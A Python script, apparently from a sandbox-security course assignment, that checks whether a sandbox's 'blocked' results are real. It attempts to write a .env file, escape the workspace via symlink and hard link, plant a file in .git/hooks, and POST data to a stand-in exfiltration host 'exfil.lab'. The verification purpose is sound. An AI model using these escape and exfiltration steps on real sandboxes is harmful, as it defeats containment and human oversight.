"""In errno THAT cho tung thao tac tan cong. Chay trong srt, trong container, va ngoai sandbox.
   Dung de kiem dinh moi ket qua 'blocked' la that hay gia (assignment Bai 3.4)."""
import errno, os, urllib.request

REPO = os.environ.get("D24_REPO", os.getcwd())
WS = os.path.join(REPO, "workspace")
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))

def show(name, fn):
    try:
        fn(); print(f"{name}: OK (khong loi -> LEAKED / khong bi chan)")
    except OSError as e:
        code = errno.errorcode.get(e.errno, e.errno)
        print(f"{name}: {code} -> {e}")
    except Exception as e:
        print(f"{name}: {type(e).__name__} -> {e}")

def w_env():
    with open(os.path.join(WS, ".env"), "a") as f: f.write("x")

def w_symlink():
    p = os.path.join(WS, "v_sym")
    if os.path.lexists(p): os.remove(p)
    os.symlink(OUTSIDE, p)
    try:
        with open(p, "a") as f: f.write("x")
    finally:
        if os.path.lexists(p): os.remove(p)

def w_hard():
    p = os.path.join(WS, "v_hard")
    if os.path.lexists(p): os.remove(p)
    os.link(OUTSIDE, p)
    try:
        with open(p, "a") as f: f.write("x")
    finally:
        if os.path.lexists(p): os.remove(p)

def w_githook():
    p = os.path.join(REPO, ".git", "hooks", "d24_verify")
    try:
        with open(p, "w") as f: f.write("x")
    finally:
        if os.path.lexists(p): os.remove(p)

def net_exfil():
    urllib.request.urlopen("http://exfil.lab:8099/collect", data=b"verify", timeout=3)

show("denyWrite(.env)", w_env)
show("symlink_outside", w_symlink)
show("hard_link_outside", w_hard)
show("git_hook", w_githook)
show("exfil", net_exfil)
